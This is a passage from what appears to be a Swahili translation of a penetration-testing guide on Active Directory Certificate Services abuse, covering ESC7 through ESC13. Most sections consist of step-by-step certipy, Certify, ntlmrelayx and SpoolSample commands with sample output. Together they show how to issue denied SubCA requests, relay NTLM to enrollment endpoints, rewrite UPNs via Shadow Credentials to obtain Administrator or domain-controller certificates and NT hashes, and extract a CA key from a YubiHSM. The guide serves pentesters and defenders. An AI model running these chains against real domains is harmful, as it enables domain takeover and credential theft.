Mbinu hii inategemea ukweli kwamba watumiaji wenye haki za ufikiaji za `Manage CA` _na_ `Manage Certificates` wanaweza **kutoa maombi ya cheti yaliyokataliwa**. Kiolezo cha cheti cha **`SubCA`** **kinaweza kushambuliwa kwa ESC1**, lakini **wasimamizi pekee** ndio wanaoweza kujiandikisha kwa kutumia kiolezo hicho. Hivyo, **mtumiaji** anaweza **kuomba** kujiandikisha kwa kutumia **`SubCA`** - ombi ambalo **litakataliwa** - lakini **kisha msimamizi anaweza kutoa cheti baadaye**.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-5"></span>Matumizi mabaya

Unaweza **kujipa haki ya ufikiaji ya `Manage Certificates`** kwa kumwongeza mtumiaji wako kama afisa mpya.

```bash
certipy ca -ca 'corp-DC-CA' -add-officer john -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully added officer 'John' on 'corp-DC-CA'
```

Kiolezo cha **`SubCA`** kinaweza **kuwashwa kwenye CA** kwa kutumia kigezo cha `-enable-template`. Kwa chaguo-msingi, kiolezo cha `SubCA` kimewashwa.

```bash
# List templates
certipy ca -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' -enable-template 'SubCA'
## If SubCA is not there, you need to enable it

# Enable SubCA
certipy ca -ca 'corp-DC-CA' -enable-template SubCA -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully enabled 'SubCA' on 'corp-DC-CA'
```

Ikiwa tumetimiza masharti ya awali ya shambulio hili, tunaweza kuanza kwa **kuomba cheti kwa kutumia kiolezo cha `SubCA`**.

**Ombi hili litakataliw**a, lakini tutahifadhi ufunguo wa faragha na kuandika kitambulisho cha ombi.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template SubCA -upn administrator@corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[-] Got error while trying to request certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
[*] Request ID is 785
Would you like to save the private key? (y/N) y
[*] Saved private key to 785.key
[-] Failed to request certificate
```

Kwa kutumia **`Manage CA` na `Manage Certificates`**, tunaweza kisha **kutoa cheti kwa ombi lililoshindwa** kwa kutumia amri ya `ca` na kigezo cha `-issue-request <request ID>`.

```bash
certipy ca -ca 'corp-DC-CA' -issue-request 785 -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully issued certificate
```

Na hatimaye, tunaweza **kupata cheti kilichotolewa** kwa amri ya `req` na kigezo cha `-retrieve <request ID>`.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -retrieve 785
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Rerieving certificate with ID 785
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'administrator@corp.local'
[*] Certificate has no object SID
[*] Loaded private key from '785.key'
[*] Saved certificate and private key to 'administrator.pfx'
```

### <span class="translation-source-anchor" id="attack-3--manage-certificates-extension-abuse-setextension"></span>Shambulizi la 3 – Matumizi Mabaya ya Ruhusa ya Kusimamia Viendelezi vya Vyeti (SetExtension)

#### <span class="translation-source-anchor" id="explanation-8"></span>Maelezo

Mbali na mbinu za kawaida za matumizi mabaya ya ESC7 (kuwezesha sifa za EDITF au kuidhinisha maombi yanayosubiri), **Certify 2.0** ilifichua mbinu mpya kabisa inayohitaji tu jukumu la *Manage Certificates* (linalojulikana pia kama **Certificate Manager / Officer**) kwenye Enterprise CA.<sup>[[3]](#references)</sup>

Mbinu ya RPC ya `ICertAdmin::SetExtension` inaweza kutekelezwa na utambulisho wowote wenye ruhusa ya *Manage Certificates*.  Ingawa kwa kawaida mbinu hii ilitumiwa na CA halali kusasisha viendelezi kwenye maombi **yanayosubiri**, mshambuliaji anaweza kuitumia vibaya **kuongeza kiendelezi cha cheti *kisicho cha chaguo-msingi*** (kwa mfano, OID maalumu ya *Certificate Issuance Policy* kama `1.1.1.1`) kwenye ombi linalosubiri kuidhinishwa.

Kwa kuwa template inayolengwa **haibainishi thamani ya chaguo-msingi ya kiendelezi hicho**, CA HAITABADILISHA thamani inayodhibitiwa na mshambuliaji ombi litakapotolewa hatimaye.  Kwa hiyo, cheti kitakachotolewa kina kiendelezi kilichochaguliwa na mshambuliaji ambacho kinaweza:

* Kukidhi mahitaji ya Application / Issuance Policy ya template nyingine zenye udhaifu (na kusababisha kupandishwa kwa upendeleo).
* Kuingiza EKU au sera za ziada zinazokipa cheti uaminifu usiotarajiwa katika mifumo ya wahusika wengine.

Kwa ufupi, *Manage Certificates* – ambayo hapo awali ilichukuliwa kuwa sehemu ya ESC7 “yenye uwezo mdogo zaidi” – sasa inaweza kutumiwa kupandisha upendeleo kikamilifu au kudumisha ufikiaji wa muda mrefu, bila kubadilisha usanidi wa CA au kuhitaji ruhusa ya *Manage CA* yenye masharti makali zaidi.

#### <span class="translation-source-anchor" id="abusing-the-primitive-with-certify-20"></span>Kutumia mbinu hii vibaya kwa Certify 2.0

1. **Wasilisha ombi la cheti ambalo litaendelea *kusubiri*.**  Hali hii inaweza kulazimishwa kwa kutumia template inayohitaji idhini ya meneja:
   ```powershell
   Certify.exe request --ca SERVER\\CA-NAME --template SecureUser --subject "CN=User" --manager-approval
   # Take note of the returned Request ID
   ```

2. **Ongeza kiendelezi maalumu kwenye ombi linalosubiri** kwa kutumia amri mpya ya `manage-ca`:
   ```powershell
   Certify.exe manage-ca --ca SERVER\\CA-NAME \
                     --request-id 1337 \
                     --set-extension "1.1.1.1=DER,10,01 01 00 00"  # fake issuance-policy OID
   ```
   *Ikiwa kiolezo bado hakifafanui kiendelezi cha *Certificate Issuance Policies*, thamani iliyo hapo juu itahifadhiwa baada ya cheti kutolewa.*

3. **Toa cheti kilichoombwa** (ikiwa jukumu lako pia lina haki za *Manage Certificates* za kuidhinisha) au subiri mwendeshaji aidhinishe ombi hilo.  Cheti kikishatolewa, kipakue:
   ```powershell
   Certify.exe request-download --ca SERVER\\CA-NAME --id 1337
   ```

4. Cheti kinachopatikana sasa kina OID ya sera ya utoaji yenye nia mbaya na kinaweza kutumika katika mashambulizi yanayofuata (k.m. ESC13, kupandisha kiwango cha ufikiaji katika domain, n.k.).

> NOTE:  Shambulizi hilohilo linaweza kutekelezwa kwa Certipy ≥ 4.7 kupitia `ca` amri na ile `-set-extension` kigezo.

## <span class="translation-source-anchor" id="ntlm-relay-to-ad-cs-http-endpoints--esc8"></span>Uelekezaji wa NTLM kwa Vituo vya HTTP vya AD CS – ESC8

### <span class="translation-source-anchor" id="explanation-9"></span>Maelezo

> [!TIP]
> Katika mazingira ambamo **AD CS imesakinishwa**, ikiwa kuna **endpoint ya uandikishaji kupitia wavuti iliyo na udhaifu** na angalau **template moja ya cheti imechapishwa** inayoruhusu **uandikishaji wa kompyuta za domain na uthibitishaji wa mteja** (kama vile ile ya chaguo-msingi **`Machine`** kiolezo), inawezekana kwa **kompyuta yoyote ambayo huduma ya spooler inafanya kazi kuathiriwa na mshambuliaji**!

Mbinu kadhaa za **kujiandikisha kwa kutumia HTTP** zinaungwa mkono na AD CS na zinapatikana kupitia majukumu ya ziada ya seva ambayo wasimamizi wanaweza kusakinisha. Miingiliano hii ya kujiandikisha kupata vyeti kwa kutumia HTTP inaweza kushambuliwa kwa **mashambulizi ya NTLM relay**. Mshambuliaji, akiwa kwenye **mashine iliyoathiriwa, anaweza kujifanya akaunti yoyote ya AD inayothibitisha utambulisho kupitia NTLM inayoingia**. Akiwa anajifanya akaunti ya mwathiriwa, mshambuliaji anaweza kufikia miingiliano hii ya wavuti ili **kuomba cheti cha uthibitishaji wa mteja kwa kutumia `User` au `Machine` violezo vya vyeti**.

- **Kiolesura cha uandikishaji kupitia wavuti** (programu ya zamani ya ASP inayopatikana katika `http://<caserver>/certsrv/`), kwa chaguo-msingi hutumia HTTP pekee, ambayo haitoi ulinzi dhidi ya mashambulizi ya NTLM relay. Zaidi ya hayo, inaruhusu waziwazi uthibitishaji wa NTLM pekee kupitia kichwa chake cha HTTP cha Authorization, hivyo kufanya mbinu salama zaidi za uthibitishaji kama Kerberos zisitumike.
- **Certificate Enrollment Service** (CES), huduma ya wavuti ya **Certificate Enrollment Policy** (CEP), na **Network Device Enrollment Service** (NDES) kwa chaguo-msingi zinaunga mkono uthibitishaji wa negotiate kupitia kichwa chao cha HTTP cha Authorization. Uthibitishaji wa negotiate **unaunga mkono zote mbili**, Kerberos na **NTLM**, hivyo kumruhusu mshambuliaji **kushusha hadi uthibitishaji wa NTLM** wakati wa mashambulizi ya relay. Ingawa huduma hizi za wavuti huwezesha HTTPS kwa chaguo-msingi, HTTPS pekee **hailindi dhidi ya mashambulizi ya NTLM relay**. Ulinzi dhidi ya mashambulizi ya NTLM relay kwa huduma za HTTPS unawezekana tu HTTPS inapounganishwa na channel binding. Kwa bahati mbaya, AD CS haiwashi Extended Protection for Authentication kwenye IIS, ambayo inahitajika kwa channel binding.<sup>[[6]](#references)</sup>

**Tatizo** la kawaida katika mashambulizi ya NTLM relay ni **muda mfupi wa vipindi vya NTLM** na kutoweza kwa mshambuliaji kuingiliana na huduma ambazo **zinahitaji utiaji saini wa NTLM**.

Hata hivyo, kizuizi hiki kinaweza kushindwa kwa kutumia shambulizi la NTLM relay kupata cheti cha mtumiaji, kwa kuwa kipindi cha uhalali wa cheti ndicho huamua muda wa kipindi cha mawasiliano, na cheti kinaweza kutumiwa na huduma ambazo **zinahitaji utiaji saini wa NTLM**. Kwa maelekezo ya kutumia cheti kilichoibiwa, rejelea:


{{#ref}}
account-persistence.md
{{#endref}}

Kikwazo kingine cha mashambulizi ya NTLM relay ni kwamba **akaunti ya mwathiriwa lazima ijithibitishe kwa mashine inayodhibitiwa na mshambuliaji**. Mshambuliaji anaweza kusubiri au kujaribu **kulazimisha** uthibitishaji huu:


{{#ref}}
../printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="abuse-6"></span>**Matumizi mabaya**

[**Certify**](https://github.com/GhostPack/Certify)ya `cas` huorodhesha **endpoint za HTTP AD CS zilizowezeshwa**:<sup>[[4]](#references)</sup>

```
Certify.exe cas
```

<figure><img src="../../../images/image (72).png" alt=""><figcaption></figcaption></figure>

Sifa ya `msPKI-Enrollment-Servers` hutumiwa na Mamlaka za Vyeti (CAs) za taasisi kuhifadhi sehemu za mwisho za Huduma ya Usajili wa Vyeti (CES). Sehemu hizi za mwisho zinaweza kuchanganuliwa na kuorodheshwa kwa kutumia zana ya **Certutil.exe**:

```
certutil.exe -enrollmentServerURL -config DC01.DOMAIN.LOCAL\DOMAIN-CA
```

<figure><img src="../../../images/image (757).png" alt=""><figcaption></figcaption></figure>

```bash
Import-Module PSPKI
Get-CertificationAuthority | select Name,Enroll* | Format-List *
```

<figure><img src="../../../images/image (940).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="abuse-with-certify"></span>Matumizi mabaya kwa kutumia Certify

```bash
## In the victim machine
# Prepare to send traffic to the compromised machine 445 port to 445 in the attackers machine
PortBender redirect 445 8445
rportfwd 8445 127.0.0.1 445
# Prepare a proxy that the attacker can use
socks 1080

## In the attackers
proxychains ntlmrelayx.py -t http://<AC Server IP>/certsrv/certfnsh.asp -smb2support --adcs --no-http-server

# Force authentication from victim to compromised machine with port forwards
execute-assembly C:\SpoolSample\SpoolSample\bin\Debug\SpoolSample.exe <victim> <compromised>
```

#### <span class="translation-source-anchor" id="abuse-with-certipy"></span>Matumizi mabaya kwa kutumia [Certipy](https://github.com/ly4k/Certipy)

Kwa chaguo-msingi, Certipy hutuma ombi la cheti kwa kutegemea templeti `Machine` au `User`, kulingana na iwapo jina la akaunti ambayo uthibitishaji wake unapokelewa na kupitishwa linaishia kwa `$`. Templeti mbadala inaweza kubainishwa kwa kutumia kigezo cha `-template`.

Kisha mbinu kama [PetitPotam](https://github.com/ly4k/PetitPotam) inaweza kutumika kulazimisha uthibitishaji. Unaposhughulika na vidhibiti vya kikoa, ni lazima ubainishe `-template DomainController`.

```bash
certipy relay -ca ca.corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Targeting http://ca.corp.local/certsrv/certfnsh.asp
[*] Listening on 0.0.0.0:445
[*] Requesting certificate for 'CORP\\Administrator' based on the template 'User'
[*] Got certificate with UPN 'Administrator@corp.local'
[*] Certificate object SID is 'S-1-5-21-980154951-4172460254-2779440654-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

## <span class="translation-source-anchor" id="no-security-extension---esc9"></span>Hakuna Kiendelezi cha Usalama - ESC9 <a href="#id-5485" id="id-5485"></a>

### <span class="translation-source-anchor" id="explanation-10"></span>Maelezo

Thamani ya **`CT_FLAG_NO_SECURITY_EXTENSION`** (`0x80000`) kwa **`msPKI-Enrollment-Flag`**, inayojulikana kama ESC9, huacha nje kiendelezi cha SID cha `szOID_NTDS_CA_SECURITY_EXT` kwenye cheti. Mifano ya zamani ya ESC9 hutegemea tabia ya uoanifu ya KDC (`StrongCertificateBindingEnforcement=1`) au njia tofauti ya Schannel yenye udhaifu katika ulinganishaji. Thamani `1` ni **mpangilio wa kihistoria wa uoanifu**, si chaguo-msingi la sasa: Microsoft inasema ubatilishaji wa mpangilio wa KDC uliacha kuungwa mkono baada ya sasisho la usalama la Windows la Septemba 9, 2025. Angalia sasisho halisi la mfumo lengwa na sehemu yake ya uthibitishaji kabla ya kutumia utaratibu wa zamani.<sup>[[7]](#references)</sup> Tazama [mwongozo wa Microsoft wa kusambaza mabadiliko](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Masharti ambayo mpangilio wa flag hii unakuwa muhimu ni pamoja na:

- Kwenye KDC ya zamani inayooana, sera inayotumika ya kufungamanisha vyeti inaruhusu ulinganishaji huo; vinginevyo, sehemu ya Schannel huwezesha kando ulinganishaji wa UPN kupitia bit ya `CertificateMappingMethods` ya `0x4`.
- Cheti kimewekewa alama ya flag ya `CT_FLAG_NO_SECURITY_EXTENSION` ndani ya mpangilio wa `msPKI-Enrollment-Flag`.
- Cheti kinabainisha EKU yoyote ya uthibitishaji wa mteja.
- Ruhusa za `GenericWrite` zinapatikana kwenye akaunti yoyote ili kuhatarisha akaunti nyingine.

### <span class="translation-source-anchor" id="abuse-scenario"></span>Mfano wa Matumizi Mabaya

Tuseme `John@corp.local` ina ruhusa za `GenericWrite` juu ya `Jane@corp.local`, kwa lengo la kuhatarisha `Administrator@corp.local`. Kiolezo cha cheti cha `ESC9`, ambacho `Jane@corp.local` inaruhusiwa kujiandikisha nacho, kimesanidiwa kuwa na flag ya `CT_FLAG_NO_SECURITY_EXTENSION` katika mpangilio wake wa `msPKI-Enrollment-Flag`.

Mwanzoni, hash ya `Jane` hupatikana kwa kutumia Shadow Credentials, kutokana na `John` kuwa na `GenericWrite`:

```bash
certipy shadow auto -username John@corp.local -password Passw0rd! -account Jane
```

Baadaye, `Jane`'s `userPrincipalName` hubadilishwa kuwa `Administrator`, huku sehemu ya domain ya `@corp.local` ikiachwa nje kimakusudi:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Marekebisho haya hayakiuki masharti, ikizingatiwa kwamba `Administrator@corp.local` inasalia tofauti kama `Administrator`ya `userPrincipalName`.

Kufuatia hili, huyo `ESC9` kiolezo cha cheti, kilichotiwa alama kuwa na udhaifu, kinaombwa kama `Jane`:

```bash
certipy req -username jane@corp.local -hashes <hash> -ca corp-DC-CA -template ESC9
```

Imebainika kuwa `userPrincipalName` ya cheti inaakisi `Administrator`, bila “object SID” yoyote.

Kwa `Jane`, `userPrincipalName` kisha inarejeshwa kwenye thamani yake ya awali, `Jane@corp.local`:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Kujaribu kuthibitisha utambulisho kwa kutumia cheti kilichotolewa sasa hutoa NT hash ya `Administrator@corp.local`. Amri lazima ijumuishe `-domain <domain>` kwa sababu cheti hakibainishi domain:

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

## <span class="translation-source-anchor" id="weak-certificate-mappings---esc10"></span>Ulinganishaji Dhaifu wa Vyeti - ESC10

### <span class="translation-source-anchor" id="explanation-11"></span>Maelezo

Sera mbili tofauti za ulinganishaji wa vyeti mara nyingi hujadiliwa chini ya ESC10. Kagua mpangilio kwenye endpoint inayoshughulikia uthibitishaji husika:

- Schannel `CertificateMappingMethods` chini ya `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\SecurityProviders\Schannel` hudhibiti ulinganishaji wa vyeti vya mteja vya TLS kwenye seva ya programu. Biti ya UPN ni `0x4`; thamani chaguo-msingi ni `0x18` (`0x8 | 0x10`) kwenye mifumo iliyosasishwa.
- KDC `StrongCertificateBindingEnforcement` chini ya `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Kdc` hapo awali ilidhibiti uoanifu wa uhusishaji wa vyeti vya Kerberos. Thamani `1` si chaguo-msingi la sasa linalotegemeka, na Microsoft ilisitisha usaidizi wa override hii kwa sasisho la usalama la Windows la Septemba 9, 2025. Hali yake pekee haielezi ulinganishaji wa UPN wa Schannel.<sup>[[7]](#references)</sup>

**Kisa cha 1**

Hapo awali, wakati KDC ya zamani ilipoheshimu `StrongCertificateBindingEnforcement=0`; hakikisha kiwango cha masasisho kwa sababu override hii haitumiki tena kwenye mifumo ya sasa iliyopata viraka.

**Kisa cha 2**

Wakati endpoint ya vyeti vya mteja ya Schannel imewasha biti ya UPN ya `CertificateMappingMethods` (`0x4`). Huu ni mpangilio tofauti na utekelezaji wa uhusishaji thabiti wa KDC na bado unahitaji cheti cha uthibitishaji wa mteja kinachoweza kutolewa, pamoja na udhibiti halisi wa sifa ya akaunti inayolinganishwa.

### <span class="translation-source-anchor" id="abuse-case-1"></span>Kisa cha Matumizi Mabaya cha 1

Katika mazingira ya zamani ambamo KDC bado inaheshimu `StrongCertificateBindingEnforcement=0`, udhibiti wa `userPrincipalName` ya akaunti unaweza kuwa sehemu ya njia ya ulinganishaji dhaifu kuelekea akaunti nyingine. Uandikishaji wa cheti unaohitajika, ulinganishaji, utambulisho lengwa, na uthibitishaji uliofanikiwa lazima vikaguliwe kila kimoja kivyake; ACE ya `GenericWrite` au thamani ya registry pekee haithibitishi kuwa akaunti imetwaliwa.

Kwa mfano, akiwa na ruhusa za `GenericWrite` juu ya `Jane@corp.local`, mshambuliaji analenga kuhatarisha `Administrator@corp.local`. Utaratibu huu unafanana na ESC9, na unaruhusu template yoyote ya cheti kutumiwa.

Mwanzoni, hash ya `Jane` inapatikana kwa kutumia Shadow Credentials, kwa kutumia vibaya `GenericWrite`.

```bash
certipy shadow autho -username John@corp.local -p Passw0rd! -a Jane
```

Baadaye, `Jane` ina `userPrincipalName` yake iliyobadilishwa kuwa `Administrator`, huku sehemu ya `@corp.local` ikiachwa kimakusudi ili kuepuka kukiuka kizuizi.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Kufuatia hili, cheti kinachowezesha uthibitishaji wa mteja kinaombwa kama `Jane`, kwa kutumia kiolezo chaguomsingi cha `User`.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

`Jane`: `userPrincipalName` yake kisha inarejeshwa katika hali yake ya awali, `Jane@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Kujithibitisha kwa kutumia cheti kilichopatikana kutatoa hash ya NT ya `Administrator@corp.local`, na hivyo kuhitaji domain ibainishwe kwenye amri kwa sababu maelezo ya domain hayapo kwenye cheti.

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

### <span class="translation-source-anchor" id="abuse-case-2"></span>Hali ya Matumizi Mabaya 2

Kwa kuwa `CertificateMappingMethods` ina alama ya biti ya `UPN` (`0x4`), akaunti A yenye ruhusa za `GenericWrite` inaweza kuhatarisha akaunti yoyote B isiyo na sifa ya `userPrincipalName`, zikiwemo akaunti za mashine na akaunti ya msimamizi wa kikoa iliyojengewa ndani `Administrator`.

Hapa, lengo ni kuhatarisha `DC$@corp.local`, kuanzia kwa kupata hash ya `Jane` kupitia Shadow Credentials, kwa kutumia `GenericWrite`.

```bash
certipy shadow auto -username John@corp.local -p Passw0rd! -account Jane
```

Kwa `Jane`, `userPrincipalName` yake kisha huwekwa kuwa `DC$@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'DC$@corp.local'
```

Cheti cha uthibitishaji wa mteja kinaombwa kama `Jane` kwa kutumia kiolezo chaguomsingi cha `User`.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

Kwa `Jane`, `userPrincipalName` yake hurejeshwa katika hali yake ya awali baada ya mchakato huu.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'Jane@corp.local'
```

Ili kuthibitisha utambulisho kupitia Schannel, chaguo la Certipy `-ldap-shell` hutumiwa, likionyesha uthibitishaji uliofaulu kama `u:CORP\DC$`.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Kupitia shell ya LDAP, amri kama `set_rbcd` huwezesha mashambulizi ya Resource-Based Constrained Delegation (RBCD), na huenda zikahatarisha kidhibiti cha kikoa.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Udhaifu huu pia unahusu akaunti yoyote ya mtumiaji isiyo na `userPrincipalName` au ambayo thamani yake hailingani na `sAMAccountName`. Akaunti chaguomsingi ya `Administrator@corp.local` ni shabaha kuu kwa sababu ya haki zake za juu za LDAP na kutokuwa na `userPrincipalName` kwa chaguomsingi.

## <span class="translation-source-anchor" id="relaying-ntlm-to-icpr---esc11"></span>Kuelekeza upya NTLM kwenda ICPR - ESC11

### <span class="translation-source-anchor" id="explanation-12"></span>Maelezo

Ikiwa CA Server haijasanidiwa kutumia `IF_ENFORCEENCRYPTICERTREQUEST`, mashambulizi ya kuelekeza upya NTLM yanaweza kufanywa bila signing kupitia huduma ya RPC. [Rejea hapa](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/).<sup>[[10]](#references)</sup>

Unaweza kutumia `certipy` kubaini ikiwa `Enforce Encryption for Requests` imezimwa, na certipy itaonyesha udhaifu wa `ESC11`.

```bash
$ certipy find -u <user>@domain.local -p 'password' -dc-ip 192.168.100.100 -stdout
Certipy v4.0.0 - by Oliver Lyak (ly4k)

Certificate Authorities
  0
    CA Name                             : DC01-CA
    DNS Name                            : DC01.domain.local
    Certificate Subject                 : CN=DC01-CA, DC=domain, DC=local
    ....
    Enforce Encryption for Requests     : Disabled
    ....
    [!] Vulnerabilities
      ESC11                             : Encryption is not enforced for ICPR requests and Request Disposition is set to Issue

```

### <span class="translation-source-anchor" id="abuse-scenario-1"></span>Hali ya matumizi mabaya

Inahitajika kusanidi seva ya relay:

```bash
$ certipy relay -target 'rpc://DC01.domain.local' -ca 'DC01-CA' -dc-ip 192.168.100.100
Certipy v4.7.0 - by Oliver Lyak (ly4k)

[*] Targeting rpc://DC01.domain.local (ESC11)
[*] Listening on 0.0.0.0:445
[*] Connecting to ncacn_ip_tcp:DC01.domain.local[135] to determine ICPR stringbinding
[*] Attacking user 'Administrator@DOMAIN'
[*] Template was not defined. Defaulting to Machine/User
[*] Requesting certificate for user 'Administrator' with template 'User'
[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 10
[*] Got certificate with UPN 'Administrator@domain.local'
[*] Certificate object SID is 'S-1-5-21-1597581903-3066826612-568686062-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

Kumbuka: Kwa vidhibiti vya kikoa, ni lazima tubainishe `-template` katika DomainController.

Au kwa kutumia [fork ya sploutchy ya impacket](https://github.com/sploutchy/impacket) :

```bash
$ ntlmrelayx.py -t rpc://192.168.100.100 -rpc-mode ICPR -icpr-ca-name DC01-CA -smb2support
```

## <span class="translation-source-anchor" id="shell-access-to-adcs-ca-with-yubihsm---esc12"></span>Ufikiaji wa shell kwenye ADCS CA yenye YubiHSM - ESC12

### <span class="translation-source-anchor" id="explanation-13"></span>Maelezo

Wasimamizi wanaweza kusanidi Certificate Authority ili ihifadhiwe kwenye kifaa cha nje kama "Yubico YubiHSM2".

Ikiwa kifaa cha USB kimeunganishwa kwenye seva ya CA kupitia port ya USB, au kupitia seva ya vifaa vya USB ikiwa seva ya CA ni mashine pepe, ufunguo wa uthibitishaji (wakati mwingine huitwa "nenosiri") unahitajika ili Key Storage Provider izalishe na kutumia funguo kwenye YubiHSM.

Ufunguo/nenosiri hili huhifadhiwa kwenye registry chini ya `HKEY_LOCAL_MACHINE\SOFTWARE\Yubico\YubiHSM\AuthKeysetPassword` kama maandishi wazi.

Tazama rejea [hapa](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm).<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-scenario-2"></span>Hali ya Matumizi Mabaya

Ikiwa ufunguo binafsi wa CA umehifadhiwa kwenye kifaa halisi cha USB na umepata ufikiaji wa shell, inawezekana kurejesha ufunguo huo.

Kwanza, unahitaji kupata cheti cha CA (hiki kinapatikana kwa umma), kisha:

```cmd
# import it to the user store with CA certificate
$ certutil -addstore -user my <CA certificate file>

# Associated with the private key in the YubiHSM2 device
$ certutil -csp "YubiHSM Key Storage Provider" -repairstore -user my <CA Common Name>
```

Hatimaye, tumia amri ya certutil `-sign` kughushi cheti kipya chochote kwa kutumia cheti cha CA na ufunguo wake wa faragha.

## <span class="translation-source-anchor" id="oid-group-link-abuse---esc13"></span>Matumizi Mabaya ya Kiungo cha Kundi la OID - ESC13

### <span class="translation-source-anchor" id="explanation-14"></span>Maelezo

Sifa ya `msPKI-Certificate-Policy` huruhusu sera ya utoaji kuongezwa kwenye kiolezo cha cheti. Vipengee vya `msPKI-Enterprise-Oid` vinavyohusika na sera za utoaji vinaweza kupatikana katika Configuration Naming Context (CN=OID,CN=Public Key Services,CN=Services) ya kontena la PKI OID. Sera inaweza kuunganishwa na kundi la AD kwa kutumia sifa ya `msDS-OIDToGroupLink` ya kipengee hiki, na hivyo kuwezesha mfumo kumtambua mtumiaji anayewasilisha cheti kana kwamba ni mwanachama wa kundi hilo. [Rejea hapa](https://posts.specterops.io/adcs-esc13-abuse-technique-fda4272fbd53).<sup>[[12]](#references)</sup>

Kwa maneno mengine, mtumiaji anapokuwa na ruhusa ya kujiandikisha kupata cheti na cheti hicho kimeunganishwa na kundi la OID, mtumiaji anaweza kurithi haki za kundi hilo.

Tumia [Check-ADCSESC13.ps1](https://github.com/JonasBK/Powershell/blob/master/Check-ADCSESC13.ps1) kupata OIDToGroupLink:

```bash
Enumerating OIDs
------------------------
OID 23541150.FCB720D24BC82FBD1A33CB406A14094D links to group: CN=VulnerableGroup,CN=Users,DC=domain,DC=local

OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
Enumerating certificate templates
------------------------
Certificate template VulnerableTemplate may be used to obtain membership of CN=VulnerableGroup,CN=Users,DC=domain,DC=local

Certificate template Name: VulnerableTemplate
OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
```

### <span class="translation-source-anchor" id="abuse-scenario-3"></span>Hali ya Matumizi Mabaya

Tafuta ruhusa ya mtumiaji inayoweza kutumia `certipy find` au `Certify.exe find /showAllPermissions`.

Ikiwa `John` ina ruhusa ya kujisajili katika `VulnerableTemplate`, mtumiaji anaweza kurithi haki za kundi la `VulnerableGroup`.

Anachohitaji kufanya ni kubainisha template; atapata cheti chenye haki za OIDToGroupLink.

```bash
certipy req -u "John@domain.local" -p "password" -dc-ip 192.168.100.100 -target "DC01.domain.local" -ca 'DC01-CA' -template 'VulnerableTemplate'
```

## <span class="translation-source-anchor" id="explicit-certificate-mapping-abuse--esc14"></span>Matumizi Mabaya ya Ulinganishaji wa Cheti Ulio Wazi — ESC14

### <span class="translation-source-anchor" id="explanation-15"></span>Maelezo

Maelezo kwenye https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc14-weak-explicit-certificate-mapping ni ya kina sana. Hapa chini kuna nukuu ya maandishi ya asili.<sup>[[14]](#references)</sup>

